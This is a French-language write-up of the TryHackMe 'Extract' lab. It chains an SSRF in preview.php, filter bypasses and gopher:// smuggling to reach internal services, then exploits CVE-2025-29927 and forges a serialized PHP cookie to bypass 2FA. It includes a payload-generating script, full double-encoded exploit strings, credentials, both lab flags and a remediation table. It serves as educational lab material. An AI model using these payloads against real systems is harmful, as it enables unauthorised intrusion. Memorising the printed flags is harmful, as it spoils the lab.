# TryHackMe — Extract (Hard)

> **Résumé de la chaîne**
> SSRF (`preview.php?url=`) → `gopher://` pour parler HTTP brut aux services internes →
> **Flag 1** via CVE-2025-29927 (contournement du middleware Next.js) →
> **Flag 2** via forge d'un cookie PHP sérialisé (bypass 2FA).
>
> Deux flags au format `THM{...}`, aucun accès système requis.

---

## 1. Reconnaissance

### Scan de ports

```
$ nmap -sS -sC -sV -p- extract.thm
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.11
80/tcp open  http    Apache httpd 2.4.58 (Ubuntu)  — "TryBookMe - Online Library"
```

Deux ports seulement : SSH et un Apache. `nuclei` confirme la stack front
(Apache 2.4.58, Bootstrap 5.3 via jsDelivr) sans vulnérabilité directe exploitable.

### Énumération de contenu

```
$ feroxbuster -u http://extract.thm/
200  /preview.php
200  /pdf/index.php
301  /management/              → /management/
403  /management/index.php          ← bloqué depuis l'extérieur
302  /management/logout.php    → index.php
301  /javascript/ ...               (modules util/events/async/isBuffer : lib de rendu)
```

Deux éléments ressortent :
- **`/management/`** existe mais renvoie **403 Forbidden** quand on l'appelle depuis l'extérieur.
  Le panneau est donc restreint par IP/origine — il faudra l'atteindre **depuis la machine
  elle-même** (indice fort pour une SSRF).
- **`preview.php`**.

### ⚠️ Fausse piste : les PDF

**C'est ici que j'ai perdu le plus de temps.** La présence de `/pdf/index.php`, d'un `test.pdf`
et des modules JS de rendu m'a fait partir sur l'idée que le site générait des PDF, et j'ai
longtemps cherché à **manipuler ces PDF pour obtenir une RCE** (injection dans le moteur de
rendu, payloads dans les métadonnées/contenu, etc.). Ce n'était **pas** la bonne approche : la
room ne passe pas par là. Le vrai point d'entrée exploitable était `preview.php` et sa SSRF.

> Leçon : une fonctionnalité « bruyante » et tentante (ici les PDF) n'est pas forcément le
> chemin voulu. Quand une piste ne donne rien après un effort sérieux, il faut savoir la mettre
> de côté et revenir cartographier les autres surfaces d'attaque plutôt que s'acharner.

### `preview.php` : une SSRF

En naviguant sur le site, on tombe sur `preview.php`, qui prend un paramètre `url` et va
**chercher le contenu de cette URL côté serveur** pour l'afficher (un aperçu de page).

```
GET /preview.php?url=<URL> HTTP/1.1
Cookie: PHPSESSID=<session du site frontal>
```

> Note : `preview.php` exige un cookie `PHPSESSID` valide du site frontal pour répondre.

C'est le symptôme typique d'une **SSRF (Server-Side Request Forgery)** : c'est le serveur,
et non mon navigateur, qui émet la requête vers l'URL que je fournis. Je peux donc le forcer
à parler à des ressources que je n'atteins pas directement.

### Les filtres, et comment les contourner

Premier réflexe (le mauvais, ici) : tenter une **LFI** avec le wrapper `file://` pour lire des
fichiers locaux.

```
?url=file:///etc/passwd      → bloqué
```

Le serveur filtre. En testant les variantes pour atteindre la boucle locale :

| Payload | Résultat |
|---|---|
| `file:///etc/passwd` | ❌ bloqué |
| `http://localhost/` | ❌ bloqué (le mot « localhost » est filtré) |
| `http://127.0.0.1/` | ✅ **passe** |

Leçon : un filtre anti-SSRF qui blackliste `localhost` mais oublie `127.0.0.1` (ou `127.1`,
`0.0.0.0`, l'IP décimale `2130706433`, l'IPv6 `[::1]`…) ne sert à rien. La boucle locale a trop
de représentations pour une blacklist.

### Fuzzing des ports internes

Puisque `127.0.0.1` passe, je m'en sers pour scanner les ports en écoute **depuis l'intérieur**
de la machine, en faisant varier le port dans l'URL :

```
?url=http://127.0.0.1:80/
?url=http://127.0.0.1:81/
...
```

(Un `ffuf`/script sur la plage de ports, en filtrant sur la taille de réponse, fait le travail.)

Résultat : en plus du `:80` (Apache, le front), un service écoute sur le **port 10000**, non
exposé à l'extérieur. En le visitant via la SSRF :

```
?url=http://127.0.0.1:10000/
```

On découvre une API interne **« TryBookMe API »**, construite en **Next.js** (App Router). La page
d'accueil interne mentionne un lien vers **`/customapi`**, et le HTML contient le marqueur
`X-Powered-By: Next.js` ainsi qu'un `buildId`. `/customapi`, lui, redirige vers `/` : il est
**protégé**.

---

## 2. Le pont vers l'interne : `gopher://`

Toute la suite repose sur `gopher://`. Avant d'exploiter quoi que ce soit, il faut comprendre
pourquoi cet outil est l'arme de prédilection en SSRF.

### C'est quoi, gopher ?

**Gopher** est un vieux protocole de 1991 (RFC 1436, port 70 par défaut), antérieur au Web.
Pour nous, un seul détail compte : **la bibliothèque `curl` — que `preview.php` utilise sous le
capot — sait parler gopher, et en gopher elle envoie des octets bruts dans la socket TCP sans
rien y ajouter.**

Format d'une URL gopher :

```
gopher://<hôte>:<port>/<type><données>
            │          │    │
            │          │    └─ le 1er caractère est le "type d'item" et N'EST PAS envoyé
            │          │       → on met un caractère sacrifié (ici "_")
            │          └─ le port cible
            └─ l'hôte cible
```

Tout ce qui suit le caractère de type est **décodé par curl puis envoyé tel quel** dans la
connexion TCP. Résultat : je peux écrire **moi-même, octet par octet, une requête HTTP complète**,
avec les en-têtes de mon choix.

### Pourquoi pas simplement `http://` ?

Avec `?url=http://127.0.0.1:10000/customapi`, je contrôle l'URL… mais **pas les en-têtes HTTP** :
curl les génère tout seul. Or les deux exploits de cette room reposent justement sur des en-têtes
(et plus tard sur un corps POST et des cookies) que je dois injecter. **Gopher me donne ce contrôle
total.** C'est aussi ce qui permet, en SSRF, de parler Redis, MySQL, SMTP, FastCGI… tout protocole
texte (principe de l'outil *Gopherus*).

### Le double encodage URL (le point qui perd tout le monde)

Le payload traverse **deux décodeurs** avant d'atteindre sa cible :

```
mon payload ──► PHP (preview.php décode 1 fois) ──► curl (décode le chemin gopher) ──► socket TCP
```

Chaque caractère spécial de ma requête HTTP (le `\r\n` = `%0D%0A`, l'espace = `%20`…) doit donc
survivre à **deux** décodages. Je l'encode deux fois :

- un vrai retour chariot `\r\n` → `%0D%0A` (ce que curl doit produire) → `%250D%250A` (ce que
  j'envoie, pour que PHP le rende en `%0D%0A`).

Si je n'encodais qu'une fois, PHP transformerait mes `%0D%0A` en vrais sauts de ligne dès la
première étape, et curl recevrait une URL remplie de caractères de contrôle qu'il refuserait.

Petit script pour générer les payloads sans se tromper :

```python
import sys, urllib.parse
path  = sys.argv[1]
extra = sys.argv[2:]  # en-têtes supplémentaires
raw = f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1:10000\r\n" \
      + "".join(h + "\r\n" for h in extra) + "Connection: close\r\n\r\n"
g = "gopher://127.0.0.1:10000/_" + urllib.parse.quote(raw, safe='')
print(urllib.parse.quote(g, safe=''))   # double encodage
```

### Lire la réponse : des poupées russes

En gopher, curl renvoie **tout** ce qui sort de la socket, y compris la ligne de statut et les
en-têtes du service interne. On obtient donc **une réponse HTTP dans une autre** :

```
┌── Réponse externe : Apache → moi (preview.php) ──────────┐
│ HTTP/1.1 200 OK   Server: Apache   Content-Type: text/plain
│                                                          │
│  ┌── Corps = octets bruts lus par curl ───────────────┐ │
│  │ HTTP/1.1 200 OK   X-Powered-By: Next.js            │ │
│  │ <!DOCTYPE html> … la vraie page interne …          │ │
│  └────────────────────────────────────────────────────┘ │
└──────────────────────────────────────────────────────────┘
```

Le bloc extérieur (`Server: Apache`, `text/plain`) = la réponse de `preview.php`.
Le bloc intérieur (`X-Powered-By: Next.js`) = la réponse du service interne. **C'est normal, ce
n'est pas un doublon.**

---

## 3. Flag 1 — Contournement du middleware Next.js (CVE-2025-29927)

### La vulnérabilité

Dans Next.js, un **middleware** est un code qui s'exécute **avant** d'atteindre une route —
typiquement pour vérifier l'authentification et rediriger les visiteurs non connectés. Ici,
`/customapi` est protégé par un middleware qui renvoie vers `/`.

**CVE-2025-29927** : Next.js utilise en interne l'en-tête `x-middleware-subrequest` pour éviter
qu'un middleware se rappelle lui-même en boucle. Il compte les occurrences du nom du middleware
dans cet en-tête ; au-delà d'un seuil (`MAX_RECURSION_DEPTH`, soit **5**), il considère la
récursion trop profonde et **saute purement et simplement le middleware**. Le bug : cet en-tête
est accepté même quand il vient de l'extérieur. En le fournissant moi-même, je fais sauter le
contrôle d'accès.

- Versions vulnérables : Next.js 11.1.4 → avant 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3.
- Valeur à envoyer (13.x–15.x) : `middleware` répété 5 fois (séparés par `:`), ou
  `src/middleware` ×5 si le projet utilise un dossier `src/`.

### L'exploitation

Requête HTTP à faire passer par gopher :

```http
GET /customapi HTTP/1.1
Host: 127.0.0.1:10000
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
Connection: close
```

Payload final (double-encodé) envoyé à `preview.php?url=` :

```
gopher%3A%2F%2F127.0.0.1%3A10000%2F_GET%2520%252Fcustomapi%2520HTTP%252F1.1%250D%250AHost%253A%2520127.0.0.1%253A10000%250D%250Ax-middleware-subrequest%253A%2520middleware%253Amiddleware%253Amiddleware%253Amiddleware%253Amiddleware%250D%250AConnection%253A%2520close%250D%250A%250D%250A
```

Cette fois la réponse interne porte `initialCanonicalUrl: "/customapi"` (et non plus `/`) : le
middleware a bien été court-circuité. La page affiche une bannière **« Maintenance! »** contenant :

- 🚩 **Flag 1** : `THM{363bec60df12c2cadbe9ff35393fa468}`
- des identifiants : **`librarian:L1br4r1AN!!`**
- une indication : utiliser le *« library portal »* pour ajouter des livres.

---

## 4. Flag 2 — Bypass de la 2FA par forge d'un cookie sérialisé

### Trouver et atteindre le portail

Le « library portal » est le `/management/` repéré au feroxbuster — celui qui renvoyait **403 en
externe**. Il est servi par le même Apache (`:80`), mais n'accepte les requêtes que depuis la
boucle locale. On continue donc via la SSRF/gopher, qui, elle, vient bien de `127.0.0.1`.

Premier piège : demander `/management` (sans slash final) renvoie un **301** vers `/management/` —
Apache n'a même pas traité la requête. En SSRF, un `3xx` dans la réponse *interne* signifie
presque toujours « tu n'as pas tapé la bonne URL, voici la vraie » ; curl ne suit pas les
redirections en gopher, il faut le faire à la main. On vise donc **`/management/`**.

### Le login (POST en gopher)

La page de login est un simple formulaire `method="POST"`, champs `username` / `password`.
On envoie les identifiants trouvés au flag 1 :

```http
POST /management/ HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 43
Connection: close

username=librarian&password=L1br4r1AN%21%21
```

Points d'attention pour un POST via gopher :
- **`Content-Length` exact** (43 ici) — trop petit et le mot de passe est tronqué, trop grand et
  Apache attend des octets qui ne viendront jamais (timeout).
- Les `!` du mot de passe → `%21` dans le corps, qui doit survivre aux deux décodages → `%252521`
  dans le payload final.

Réponse interne :

```http
HTTP/1.1 302 Found
Set-Cookie: PHPSESSID=u4vtokmm5kqc7abp8lv0vaq6o7; path=/
Set-Cookie: auth_token=O%3A9%3A%22AuthToken%22%3A1%3A%7Bs%3A9%3A%22validated%22%3Bb%3A0%3B%7D; ... path=/
Location: 2fa.php
```

Login réussi (302), et le serveur pose deux cookies puis redirige vers `2fa.php` (relatif →
`/management/2fa.php`).

### La faille : l'état de 2FA vit dans un cookie que je contrôle

En URL-décodant le cookie `auth_token` :

```
O:9:"AuthToken":1:{s:9:"validated";b:0;}
```

C'est un **objet PHP sérialisé** :
- `O:9:"AuthToken"` → objet de la classe `AuthToken`
- `1:{ ... }` → 1 propriété
- `s:9:"validated";b:0;` → propriété `validated`, booléen **`false`**

Autrement dit, le serveur stocke « la 2FA est-elle validée ? » **côté client**, dans un cookie.
Or un cookie est une donnée fournie par l'utilisateur. Il suffit de passer `b:0` → `b:1`
(`false` → `true`) pour se déclarer soi-même validé.

### L'exploitation

On rejoue `/management/2fa.php` en renvoyant le `PHPSESSID` **et** l'`auth_token` forgé :

```http
GET /management/2fa.php HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=u4vtokmm5kqc7abp8lv0vaq6o7; auth_token=O%3A9%3A%22AuthToken%22%3A1%3A%7Bs%3A9%3A%22validated%22%3Bb%3A1%3B%7D
Connection: close
```

(dans le payload gopher, chaque `%` du cookie devient `%2525` pour survivre aux deux décodages.)

Réponse : **200 OK**, page *« 2FA Complete »* :

- 🚩 **Flag 2** : `THM{804326748394ff9fb288e059653f0db7}`

---

## 5. Leçons & remédiation

| Faille | Cause | Correctif |
|---|---|---|
| SSRF | `preview.php` va chercher une URL fournie par l'utilisateur | Allowlist stricte de domaines/schémas ; interdire les IP de boucle locale/privées **sous toutes leurs formes**, pas par blacklist de mots |
| Filtre contournable | blacklist `localhost`, `file://` mais pas `127.0.0.1` | Valider par résolution DNS + comparaison d'IP, jamais par motif textuel |
| CVE-2025-29927 | Next.js fait confiance à `x-middleware-subrequest` venu de l'extérieur | Mettre Next.js à jour (≥ 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3) ; ne jamais placer le contrôle d'accès **uniquement** dans le middleware |
| Bypass 2FA | État d'authentification stocké dans un cookie sérialisé côté client | Garder l'état sensible **en session serveur** (`$_SESSION`) ; si une donnée doit transiter par le client, la **signer** (HMAC). Ne jamais `unserialize()` une entrée utilisateur |

> **Bonus / piste non nécessaire ici** : comme `auth_token` est `unserialize()` côté serveur, un
> attaquant pourrait, au-delà du simple booléen, forger une chaîne de gadgets (`__wakeup` /
> `__destruct`) selon les classes présentes dans l'appli — classique *insecure deserialization*
> pouvant mener au RCE. Les deux flags de la room ne l'exigent pas.

---

## Flags

| # | Flag |
|---|---|
| 1 | `THM{363bec60df12c2cadbe9ff35393fa468}` |
| 2 | `THM{804326748394ff9fb288e059653f0db7}` |
